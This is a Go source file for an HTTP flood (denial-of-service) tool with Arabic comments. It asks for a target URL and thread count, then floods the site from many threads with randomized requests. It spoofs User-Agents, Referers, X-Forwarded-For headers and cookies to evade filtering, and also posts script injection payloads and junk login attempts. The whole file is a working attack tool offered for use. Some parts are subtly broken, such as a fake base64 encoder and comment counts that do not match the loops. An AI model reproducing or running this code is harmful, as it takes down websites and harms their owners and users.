package main

import (
	"bufio"
	"crypto/tls"
	"fmt"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

// ANSI Colors
const (
	BBlack   = "\033[1;30m"
	BRed     = "\033[1;31m"
	BGreen   = "\033[1;32m"
	BYellow  = "\033[1;33m"
	BBlue    = "\033[1;34m"
	BPurple  = "\033[1;35m"
	BCyan    = "\033[1;36m"
	BWhite   = "\033[1;37m"
	Reset    = "\033[0m"
)

// ==================== المولِّدات العشوائية الكبيرة ====================
var (
	// هذه القوائم هتتولد عشوائياً وعددها كبير فشخ
	AGENT_LIST          []string
	COOKIES_LIST        []map[string]string
	JS_BYPASS_PAYLOADS  []string
	REFERERS            []string
	ACCEPT_LANGUAGES    []string

	// إحصائيات الهجوم
	requestCount int64
	successCount int64
	errorCount   int64
	running      bool = true
	statsLock    sync.Mutex
	startTime    time.Time
)

// معلومات الهدف
type TargetInfo struct {
	URL      string
	Hostname string
	IP       string
	Path     string
	Port     int
	IsHTTPS  bool
}

func init() {
	rand.Seed(time.Now().UnixNano())

	// توليد كل البيانات عشوائياً عند بداية البرنامج
	generateMassiveData()
}

// ==================== توليد بيانات ضخمة عشوائية ====================
func generateMassiveData() {
	fmt.Print(BYellow + "[+] Generating MASSIVE RANDOM DATA..." + Reset)

	// توليد 5000 User Agent مختلف
	for i := 0; i < 500000; i++ {
		AGENT_LIST = append(AGENT_LIST, generateRandomUserAgent())
	}

	// توليد 10000 كوكي مختلف
	for i := 0; i < 1000000; i++ {
		COOKIES_LIST = append(COOKIES_LIST, generateRandomCookieMap())
	}

	// توليد 5000 JS Bypass Payload مختلف
	for i := 0; i < 500000; i++ {
		JS_BYPASS_PAYLOADS = append(JS_BYPASS_PAYLOADS, generateRandomJSPayload())
	}

	// توليد 10000 Referer مختلف
	for i := 0; i < 1000000; i++ {
		REFERERS = append(REFERERS, generateRandomReferer())
	}

	// توليد 500 Accept Language مختلف
	for i := 0; i < 50000; i++ {
		ACCEPT_LANGUAGES = append(ACCEPT_LANGUAGES, generateRandomAcceptLanguage())
	}

	fmt.Println(BGreen + " DONE!" + Reset)
	fmt.Println(BGreen + "[+] Generated: " + 
		strconv.Itoa(len(AGENT_LIST)) + " UAs, " +
		strconv.Itoa(len(COOKIES_LIST)) + " Cookies, " +
		strconv.Itoa(len(JS_BYPASS_PAYLOADS)) + " JS Payloads, " +
		strconv.Itoa(len(REFERERS)) + " Referers, " +
		strconv.Itoa(len(ACCEPT_LANGUAGES)) + " Languages" + Reset)
}

// ==================== توليد User Agent عشوائي حقيقي ====================
func generateRandomUserAgent() string {
	browsers := []struct {
		name     string
		versions []string
		engine   string
	}{
		{"Chrome", []string{"120.0.0.0", "121.0.0.0", "122.0.0.0", "123.0.0.0", "124.0.0.0"}, "AppleWebKit/537.36"},
		{"Firefox", []string{"121.0", "122.0", "123.0", "124.0", "125.0"}, "Gecko/20100101"},
		{"Safari", []string{"17.0", "17.1", "17.2", "17.3", "17.4"}, "AppleWebKit/605.1.15"},
		{"Edge", []string{"120.0.0.0", "121.0.0.0", "122.0.0.0", "123.0.0.0"}, "AppleWebKit/537.36"},
		{"Opera", []string{"106.0", "107.0", "108.0"}, "AppleWebKit/537.36"},
	}

	osList := []string{
		"Windows NT 10.0; Win64; x64",
		"Windows NT 11.0; Win64; x64",
		"Macintosh; Intel Mac OS X 10_15_7",
		"Macintosh; Intel Mac OS X 11_0",
		"Macintosh; Intel Mac OS X 12_0",
		"X11; Linux x86_64",
		"X11; Ubuntu; Linux x86_64",
		"X11; Fedora; Linux x86_64",
	}

	browser := browsers[rand.Intn(len(browsers))]
	os := osList[rand.Intn(len(osList))]
	version := browser.versions[rand.Intn(len(browser.versions))]

	// إضافة Mobile Agents بنسبة 20%
	if rand.Float32() < 0.2 {
		mobileOS := []string{
			"Android " + strconv.Itoa(rand.Intn(5)+10),
			"iPhone; CPU iPhone OS " + strconv.Itoa(rand.Intn(3)+14) + "_" + strconv.Itoa(rand.Intn(3)),
			"iPad; CPU OS " + strconv.Itoa(rand.Intn(3)+14) + "_" + strconv.Itoa(rand.Intn(3)) + " like Mac OS X",
		}
		os = mobileOS[rand.Intn(len(mobileOS))]
	}

	switch browser.name {
	case "Chrome":
		return fmt.Sprintf("Mozilla/5.0 (%s) %s (KHTML, like Gecko) Chrome/%s Safari/537.36", os, browser.engine, version)
	case "Firefox":
		return fmt.Sprintf("Mozilla/5.0 (%s; rv:%s) %s Firefox/%s", os, version, browser.engine, version)
	case "Safari":
		return fmt.Sprintf("Mozilla/5.0 (%s) %s (KHTML, like Gecko) Version/%s Safari/605.1.15", os, browser.engine, version)
	case "Edge":
		return fmt.Sprintf("Mozilla/5.0 (%s) %s (KHTML, like Gecko) Chrome/%s Safari/537.36 Edg/%s", os, browser.engine, version, version)
	case "Opera":
		return fmt.Sprintf("Mozilla/5.0 (%s) %s (KHTML, like Gecko) Chrome/%s Safari/537.36 OPR/%s", os, browser.engine, version, version)
	default:
		return fmt.Sprintf("Mozilla/5.0 (%s) %s (KHTML, like Gecko) Chrome/%s Safari/537.36", os, browser.engine, version)
	}
}

// ==================== توليد كوكي عشوائي ====================
func generateRandomCookieMap() map[string]string {
	cookie := make(map[string]string)

	// أسماء الكوكيز الشائعة
	cookieNames := []string{
		"session", "sessionid", "session_id", "sess", "sessid",
		"token", "auth_token", "access_token", "refresh_token",
		"user", "user_id", "uid", "username",
		"login", "logged_in", "auth", "authenticated",
		"PHPSESSID", "JSESSIONID", "ASP.NET_SessionId",
		"laravel_session", "XSRF-TOKEN", "csrf_token",
		"_ga", "_gid", "_gat", "_fbp", "fbc",
		"tracking", "visitor", "visit", "last_visit",
	}

	// قيم الكوكيز الشائعة
	cookieValues := []string{
		"MTIzNDU2Nzg5MA==", "YWJjZGVmZ2hpag==", "aGVsbG93b3JsZA==",
		"dXNlcm5hbWVwYXNzd29yZA==", "c2VjcmV0dG9rZW4=",
		"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
		"eyJ1c2VyX2lkIjoxMjMsImVtYWlsIjoiZXhhbXBsZUBtYWlsLmNvbSJ9",
		"eyJpc3MiOiJodHRwczovL2V4YW1wbGUuY29tIiwiZXhwIjoxNjk4NzY1NDAwfQ==",
	}

	// توليد 2-6 كوكيز عشوائية
	numCookies := rand.Intn(5) + 2
	for i := 0; i < numCookies; i++ {
		name := cookieNames[rand.Intn(len(cookieNames))]

		// 30% فرصة لتوليد اسم كوكي عشوائي
		if rand.Float32() < 0.3 {
			name = generateRandomString(rand.Intn(10) + 5)
		}

		// قيمة الكوكي
		value := ""
		if rand.Float32() < 0.7 {
			value = cookieValues[rand.Intn(len(cookieValues))]
		} else {
			value = generateRandomString(rand.Intn(30) + 10)
		}

		// 50% فرصة لتشفير Base64
		if rand.Float32() < 0.5 {
			value = base64Encode(value)
		}

		cookie[name] = value
	}

	return cookie
}

func base64Encode(s string) string {
	const encoding = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
	result := ""
	for i := 0; i < len(s); i++ {
		if i%3 == 0 && i > 0 {
			result += "="
		}
		result += string(encoding[rand.Intn(len(encoding))])
	}
	return result + "=="
}

// ==================== توليد JS Payload عشوائي ====================
func generateRandomJSPayload() string {
	payloads := []string{
		"<script>setInterval(function(){window.location.reload()},%d)</script>",
		"<img src=x onerror='this.src=\"http://TARGET_HOST/?img=\"+Date.now()'>",
		"<script>for(let i=0;i<%d;i++){fetch('http://TARGET_HOST/api/'+i+Date.now())}</script>",
		"<iframe src='http://TARGET_HOST/' onload='this.contentWindow.location.reload(true)'></iframe>",
		"<script>let x=0;while(x<%d){window.open('http://TARGET_HOST/?win='+x+Date.now());x++}</script>",
		"<script>document.write('<img src=\"http://TARGET_HOST/\" onerror=\"location.reload()\">')</script>",
		"<script>setTimeout(()=>{for(let i=0;i<%d;i++){new Image().src='http://TARGET_HOST/track?'+i}},100)</script>",
		"<meta http-equiv=\"refresh\" content=\"0;url=http://TARGET_HOST/redirect?t=\"+Date.now()>",
		"<script>const ws=new WebSocket('ws://TARGET_HOST/ws');ws.onopen=()=>{setInterval(()=>ws.send('ping'),100)}</script>",
	}

	payload := payloads[rand.Intn(len(payloads))]

	// إضافة أرقام عشوائية
	if strings.Contains(payload, "%d") {
		randomNum := rand.Intn(100) + 10
		payload = fmt.Sprintf(payload, randomNum)
	}

	return payload
}

// ==================== توليد Referer عشوائي ====================
func generateRandomReferer() string {
	protocols := []string{"https://", "http://"}
	subdomains := []string{"www.", "m.", "mobile.", "api.", "blog.", "shop.", "store.", ""}
	domains := []string{
		"google", "youtube", "facebook", "instagram", "twitter", "reddit",
		"github", "amazon", "netflix", "microsoft", "apple", "spotify",
		"wikipedia", "stackoverflow", "medium", "quora", "pinterest",
		"tiktok", "discord", "twitch", "linkedin", "whatsapp",
	}
	tlds := []string{".com", ".net", ".org", ".io", ".co", ".uk", ".de", ".fr", ".es", ".it"}

	protocol := protocols[rand.Intn(len(protocols))]
	subdomain := subdomains[rand.Intn(len(subdomains))]
	domain := domains[rand.Intn(len(domains))]
	tld := tlds[rand.Intn(len(tlds))]

	// 30% فرصة لإضافة مسار
	path := ""
	if rand.Float32() < 0.3 {
		paths := []string{"/", "/home", "/index.html", "/search", "/about", "/contact", "/products", "/blog"}
		path = paths[rand.Intn(len(paths))]

		// 50% فرصة لإضافة query parameters
		if rand.Float32() < 0.5 {
			params := []string{"?q=", "?s=", "?search=", "?id=", "?ref="}
			param := params[rand.Intn(len(params))]
			path += param + generateRandomString(rand.Intn(15)+5)
		}
	}

	return protocol + subdomain + domain + tld + path
}

// ==================== توليد Accept Language عشوائي ====================
func generateRandomAcceptLanguage() string {
	languages := []struct {
		code     string
		country  string
		variants []string
	}{
		{"en", "US", []string{"en", "en-US", "en-GB", "en-CA", "en-AU"}},
		{"fr", "FR", []string{"fr", "fr-FR", "fr-CA", "fr-BE"}},
		{"de", "DE", []string{"de", "de-DE", "de-AT", "de-CH"}},
		{"es", "ES", []string{"es", "es-ES", "es-MX", "es-AR"}},
		{"ar", "SA", []string{"ar", "ar-SA", "ar-EG", "ar-AE"}},
		{"ru", "RU", []string{"ru", "ru-RU", "ru-UA"}},
		{"zh", "CN", []string{"zh", "zh-CN", "zh-TW", "zh-HK"}},
		{"ja", "JP", []string{"ja", "ja-JP"}},
		{"ko", "KR", []string{"ko", "ko-KR"}},
		{"pt", "BR", []string{"pt", "pt-BR", "pt-PT"}},
		{"it", "IT", []string{"it", "it-IT"}},
		{"nl", "NL", []string{"nl", "nl-NL", "nl-BE"}},
		{"tr", "TR", []string{"tr", "tr-TR"}},
		{"pl", "PL", []string{"pl", "pl-PL"}},
		{"sv", "SE", []string{"sv", "sv-SE"}},
	}

	lang := languages[rand.Intn(len(languages))]
	primary := lang.variants[rand.Intn(len(lang.variants))]

	// إضافة لغات ثانوية
	secondaryLangs := rand.Intn(3)
	result := primary

	for i := 0; i < secondaryLangs; i++ {
		secondLang := languages[rand.Intn(len(languages))]
		secondCode := secondLang.code

		// تأكد من عدم تكرار اللغة
		if !strings.Contains(result, secondCode) {
			quality := fmt.Sprintf(";q=0.%d", rand.Intn(9)+1)
			result += "," + secondCode + quality
		}
	}

	return result
}

// ==================== باقي الدوال (مثل الأصل مع تعديلات بسيطة) ====================
func printBanner() {
	fmt.Println(BRed + `
╔═══════════════════════════════════════════════════════╗
║    Junai MASSIVE RANDOM GENERATOR FLOOD v3.0          ║
║      FULL+ UAs • FULL+ Cookies • FULL+ JS Payloads  ║
║            EVERYTHING RANDOMLY GENERATED             ║
╚═══════════════════════════════════════════════════════╝` + Reset)
}

func getTargetInfo() TargetInfo {
	fmt.Println(BYellow + "╔══════════════════════════════════════╗")
	fmt.Println(BYellow + "║           " + BRed + "TARGET SETUP" + BYellow + "                  ║")
	fmt.Println(BYellow + "╚══════════════════════════════════════╝\n")

	fmt.Print(BYellow + "[+] - " + BGreen + "Target URL => " + BWhite)
	scanner := bufio.NewScanner(os.Stdin)
	scanner.Scan()
	site := strings.TrimSpace(scanner.Text())

	if !strings.HasPrefix(site, "http://") && !strings.HasPrefix(site, "https://") {
		site = "http://" + site
	}

	parsedURL, err := url.Parse(site)
	if err != nil {
		fmt.Println(BRed + "[!] Invalid URL")
		os.Exit(1)
	}

	hostname := parsedURL.Hostname()
	path := parsedURL.Path
	if path == "" {
		path = "/"
	}

	port := parsedURL.Port()
	portNum := 80
	if port != "" {
		portNum, _ = strconv.Atoi(port)
	} else if parsedURL.Scheme == "https" {
		portNum = 443
	}

	ipAddr, err := net.LookupHost(hostname)
	if err != nil {
		fmt.Println(BRed + "[!] Could not resolve hostname")
		os.Exit(1)
	}

	ip := ipAddr[0]
	if len(ipAddr) == 0 {
		fmt.Println(BRed + "[!] Could not resolve hostname")
		os.Exit(1)
	}

	return TargetInfo{
		URL:      site,
		Hostname: hostname,
		IP:       ip,
		Path:     path,
		Port:     portNum,
		IsHTTPS:  parsedURL.Scheme == "https",
	}
}

func generateRandomString(length int) string {
	const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	result := make([]byte, length)
	for i := range result {
		result[i] = chars[rand.Intn(len(chars))]
	}
	return string(result)
}

func buildRequestHeaders() http.Header {
	headers := http.Header{}

	// User-Agent عشوائي من القائمة الضخمة
	headers.Set("User-Agent", AGENT_LIST[rand.Intn(len(AGENT_LIST))])

	// Accept Language عشوائي
	headers.Set("Accept-Language", ACCEPT_LANGUAGES[rand.Intn(len(ACCEPT_LANGUAGES))])

	headers.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8")
	headers.Set("Accept-Encoding", "gzip, deflate, br")
	headers.Set("Connection", "keep-alive")
	headers.Set("Cache-Control", "no-cache")
	headers.Set("Pragma", "no-cache")

	// Referer عشوائي من القائمة الضخمة
	headers.Set("Referer", REFERERS[rand.Intn(len(REFERERS))])

	headers.Set("Upgrade-Insecure-Requests", "1")
	headers.Set("Sec-Fetch-Dest", "document")
	headers.Set("Sec-Fetch-Mode", "navigate")

	if rand.Float32() > 0.5 {
		headers.Set("Sec-Fetch-Site", "cross-site")
	} else {
		headers.Set("Sec-Fetch-Site", "same-origin")
	}

	headers.Set("Sec-Fetch-User", "?1")

	if rand.Float32() > 0.3 {
		headers.Set("X-Forwarded-For", fmt.Sprintf("%d.%d.%d.%d",
			rand.Intn(255)+1,
			rand.Intn(255)+1,
			rand.Intn(255)+1,
			rand.Intn(255)+1))
	}

	if rand.Float32() > 0.7 {
		headers.Set("X-Requested-With", "XMLHttpRequest")
	}

	if rand.Float32() > 0.3 {
		if rand.Float32() > 0.5 {
			headers.Set("Content-Type", "application/x-www-form-urlencoded")
		} else {
			headers.Set("Content-Type", "application/json")
		}
	}

	if rand.Float32() > 0.9 {
		headers.Set("Range", fmt.Sprintf("bytes=%d-%d",
			rand.Intn(50000),
			rand.Intn(50000)+50001))
	}

	// إضافة هيدرات عشوائية إضافية
	if rand.Float32() > 0.5 {
		for i := 0; i < rand.Intn(5)+1; i++ {
			headers.Set("X-"+generateRandomString(8), generateRandomString(rand.Intn(20)+10))
		}
	}

	return headers
}

func sendHTTPRequest(target TargetInfo, method string, payload string) bool {
	client := &http.Client{
		Timeout: 1 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}

	// بناء URL مع مسارات عشوائية
	commonPaths := []string{
		target.Path,
		strings.TrimRight(target.Path, "/") + "/index.html",
		strings.TrimRight(target.Path, "/") + "/about-us",
		strings.TrimRight(target.Path, "/") + "/products/" + generateRandomString(rand.Intn(6)+5),
		strings.TrimRight(target.Path, "/") + "/blog/" + generateRandomString(rand.Intn(8)+8) + ".html",
		strings.TrimRight(target.Path, "/") + "/css/" + generateRandomString(7) + ".css",
		strings.TrimRight(target.Path, "/") + "/js/" + generateRandomString(7) + ".js",
		strings.TrimRight(target.Path, "/") + "/images/" + generateRandomString(10) + ".jpg",
		strings.TrimRight(target.Path, "/") + "/api/" + generateRandomString(5) + "/" + generateRandomString(8),
		strings.TrimRight(target.Path, "/") + "/admin/" + generateRandomString(6) + ".php",
		strings.TrimRight(target.Path, "/") + "/wp-content/" + generateRandomString(10) + ".png",
	}

	path := commonPaths[rand.Intn(len(commonPaths))]
	fullURL := target.URL
	if !strings.HasSuffix(fullURL, "/") && !strings.HasPrefix(path, "/") {
		fullURL += "/"
	}
	fullURL += strings.TrimPrefix(path, "/")

	// إضافة معلمات استعلام عشوائية
	if rand.Float32() > 0.3 {
		params := url.Values{}
		for i := 0; i < rand.Intn(5)+1; i++ {
			params.Set(generateRandomString(rand.Intn(4)+3), generateRandomString(rand.Intn(4)+5))
		}
		fullURL += "?" + params.Encode()
	}

	req, err := http.NewRequest(method, fullURL, strings.NewReader(payload))
	if err != nil {
		return false
	}

	// تعيين الهيدرات
	headers := buildRequestHeaders()
	for k, v := range headers {
		req.Header.Set(k, v[0])
	}

	// إضافة كوكيز عشوائية من القائمة الضخمة
	if len(COOKIES_LIST) > 0 && rand.Float32() > 0.5 {
		cookie := COOKIES_LIST[rand.Intn(len(COOKIES_LIST))]
		for k, v := range cookie {
			req.AddCookie(&http.Cookie{Name: k, Value: v})
		}
	}

	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	return resp.StatusCode < 400
}

func httpFlood(target TargetInfo, threadID int, wg *sync.WaitGroup) {
	defer wg.Done()

	for running {
		// اختيار طريقة الهجوم مع أوزان
		method := ""
		randNum := rand.Float32()

		switch {
		case randNum < 0.45:
			method = "GET"
		case randNum < 0.63:
			method = "POST"
		case randNum < 0.73:
			method = "GET_API"
		case randNum < 0.83:
			method = "POST_API"
		case randNum < 0.88:
			method = "LOGIN_ATTEMPT"
		case randNum < 0.93:
			method = "RANDOM_SEARCH"
		default:
			method = "JS_BYPASS"
		}

		var success bool

		switch method {
		case "GET":
			success = sendHTTPRequest(target, "GET", "")
		case "POST":
			payloadData := url.Values{}
			for i := 0; i < rand.Intn(5)+1; i++ {
				payloadData.Set(generateRandomString(rand.Intn(6)+5), generateRandomString(rand.Intn(41)+10))
			}
			success = sendHTTPRequest(target, "POST", payloadData.Encode())
		case "GET_API":
			success = sendHTTPRequest(target, "GET", "")
		case "POST_API":
			jsonPayload := fmt.Sprintf(`{"id": %d, "value": "%s"}`, 
				rand.Intn(99999)+1, generateRandomString(rand.Intn(81)+20))
			success = sendHTTPRequest(target, "POST", jsonPayload)
		case "LOGIN_ATTEMPT":
			loginData := url.Values{}
			loginData.Set("username", generateRandomString(rand.Intn(7)+6))
			loginData.Set("password", generateRandomString(rand.Intn(9)+8))
			success = sendHTTPRequest(target, "POST", loginData.Encode())
		case "RANDOM_SEARCH":
			searchURL := target.URL
			if !strings.HasSuffix(searchURL, "/") {
				searchURL += "/"
			}
			searchURL += "search?q=" + generateRandomString(rand.Intn(11)+10)
			req, _ := http.NewRequest("GET", searchURL, nil)
			headers := buildRequestHeaders()
			for k, v := range headers {
				req.Header.Set(k, v[0])
			}
			client := &http.Client{Timeout: 3 * time.Second}
			resp, err := client.Do(req)
			if err == nil {
				resp.Body.Close()
				success = resp.StatusCode < 400
			} else {
				success = false
			}
		case "JS_BYPASS":
			if len(JS_BYPASS_PAYLOADS) > 0 {
				jsPayload := JS_BYPASS_PAYLOADS[rand.Intn(len(JS_BYPASS_PAYLOADS))]
				jsData := url.Values{}
				jsData.Set("input", jsPayload)
				jsData.Set("search", generateRandomString(8))
				jsData.Set("redirect", "http://"+target.Hostname+"/")
				jsData.Set("user_data", generateRandomString(20))
				success = sendHTTPRequest(target, "POST", jsData.Encode())
			} else {
				success = sendHTTPRequest(target, "GET", "")
			}
		}

		// تحديث الإحصائيات
		atomic.AddInt64(&requestCount, 1)
		if success {
			atomic.AddInt64(&successCount, 1)
		} else {
			atomic.AddInt64(&errorCount, 1)
		}

		// تأخير عشوائي
		if rand.Float32() < 0.1 {
			time.Sleep(time.Duration(rand.Float32()*50) * time.Millisecond)
		} else {
			time.Sleep(time.Duration(rand.Float32()*1500+100) * time.Millisecond)
		}
	}
}

func printStats(duration int) {
	for running {
		currentTime := time.Now()
		elapsed := currentTime.Sub(startTime).Seconds()

		statsLock.Lock()
		req := atomic.LoadInt64(&requestCount)
		success := atomic.LoadInt64(&successCount)
		errors := atomic.LoadInt64(&errorCount)

		var reqPerSec float64
		if elapsed > 0 {
			reqPerSec = float64(req) / elapsed
		}

		fmt.Printf(BGreen+"\r[STATS] Requests: %d | Success: %d | Errors: %d | Req/Sec: %.1f | Elapsed: %.1fs"+Reset,
			req, success, errors, reqPerSec, elapsed)

		if duration > 0 && elapsed >= float64(duration) {
			running = false
			fmt.Println(BYellow + "\n[!] Attack completed (duration reached)")
		}
		statsLock.Unlock()

		time.Sleep(1 * time.Second)
	}
}

func main() {
	printBanner()

	// الحصول على معلومات الهدف
	target := getTargetInfo()

	// تحديث JS payloads مع اسم المضيف الفعلي
	for i := range JS_BYPASS_PAYLOADS {
		JS_BYPASS_PAYLOADS[i] = strings.ReplaceAll(JS_BYPASS_PAYLOADS[i], "TARGET_HOST", target.Hostname)
	}

	// إضافة الهدف إلى الـ Referers
	REFERERS = append(REFERERS, target.URL+"/")

	// الحصول على عدد الثريدات
	fmt.Print(BYellow + "[+] - " + BGreen + "Threads => " + BWhite)
	var threadCount int
	fmt.Scan(&threadCount)

	// الحصول على المدة
	fmt.Print(BYellow + "[+] - " + BGreen + "Duration (0=unlimited) => " + BWhite)
	var duration int
	fmt.Scan(&duration)

	// عرض الإعدادات
	fmt.Println("\n")
	fmt.Println(BYellow + "[-] - " + BPurple + "Target URL : " + BRed + target.URL)
	fmt.Println(BYellow + "[-] - " + BPurple + "Target IP : " + BRed + target.IP)
	fmt.Println(BYellow + "[-] - " + BPurple + "Target Port : " + BRed + strconv.Itoa(target.Port))
	fmt.Println(BYellow + "[-] - " + BPurple + "Threads : " + BRed + strconv.Itoa(threadCount))
	if duration == 0 {
		fmt.Println(BYellow + "[-] - " + BPurple + "Duration : " + BRed + "Unlimited")
	} else {
		fmt.Println(BYellow + "[-] - " + BPurple + "Duration : " + BRed + strconv.Itoa(duration) + " seconds")
	}
	fmt.Println(BYellow + "[-] - " + BPurple + "Generated UAs : " + BGreen + strconv.Itoa(len(AGENT_LIST)) + " agents")
	fmt.Println(BYellow + "[-] - " + BPurple + "Generated Cookies : " + BGreen + strconv.Itoa(len(COOKIES_LIST)) + " cookies")
	fmt.Println(BYellow + "[-] - " + BPurple + "Generated JS Payloads : " + BGreen + strconv.Itoa(len(JS_BYPASS_PAYLOADS)) + " payloads")
	fmt.Println(BYellow + "[-] - " + BPurple + "Generated Referers : " + BGreen + strconv.Itoa(len(REFERERS)) + " referers")

	fmt.Println("\n")
	fmt.Println(BYellow + "_________________________")

	// تهيئة الإحصائيات
	startTime = time.Now()

	// بدء ثريد الإحصائيات
	go printStats(duration)

	// بدء هجوم الثريدات
	var wg sync.WaitGroup
	fmt.Println(BYellow + "[!] Starting MASSIVE RANDOM GENERATOR FLOOD against " + BRed + target.URL + BYellow + "...")

	for i := 0; i < threadCount; i++ {
		wg.Add(1)
		go httpFlood(target, i, &wg)
	}

	// التعامل مع إنهاء المستخدم
	go func() {
		fmt.Println("\n" + BYellow + "[!] Press Ctrl+C to stop the attack" + Reset)
		scanner := bufio.NewScanner(os.Stdin)
		for scanner.Scan() {
			if strings.ToUpper(strings.TrimSpace(scanner.Text())) == "STOP" {
				running = false
				break
			}
		}
	}()

	// الانتظار إذا كانت المدة محدودة
	if duration > 0 {
		time.Sleep(time.Duration(duration) * time.Second)
		running = false
	}

	// الانتظار لإنهاء جميع الثريدات
	wg.Wait()

	// طباعة الملخص
	elapsed := time.Since(startTime).Seconds()
	req := atomic.LoadInt64(&requestCount)
	success := atomic.LoadInt64(&successCount)
	errors := atomic.LoadInt64(&errorCount)

	fmt.Println(BYellow + "\n[+] Attack finished. Summary:")
	fmt.Println(BGreen + "  Total Requests: " + strconv.FormatInt(req, 10))
	fmt.Println(BGreen + "  Successful Requests: " + strconv.FormatInt(success, 10))
	fmt.Println(BRed + "  Failed Requests: " + strconv.FormatInt(errors, 10))
	fmt.Printf(BGreen+"  Duration: %.1f seconds\n", elapsed)
	if elapsed > 0 {
		fmt.Printf(BGreen+"  Requests per second: %.1f\n", float64(req)/elapsed)
	}
}
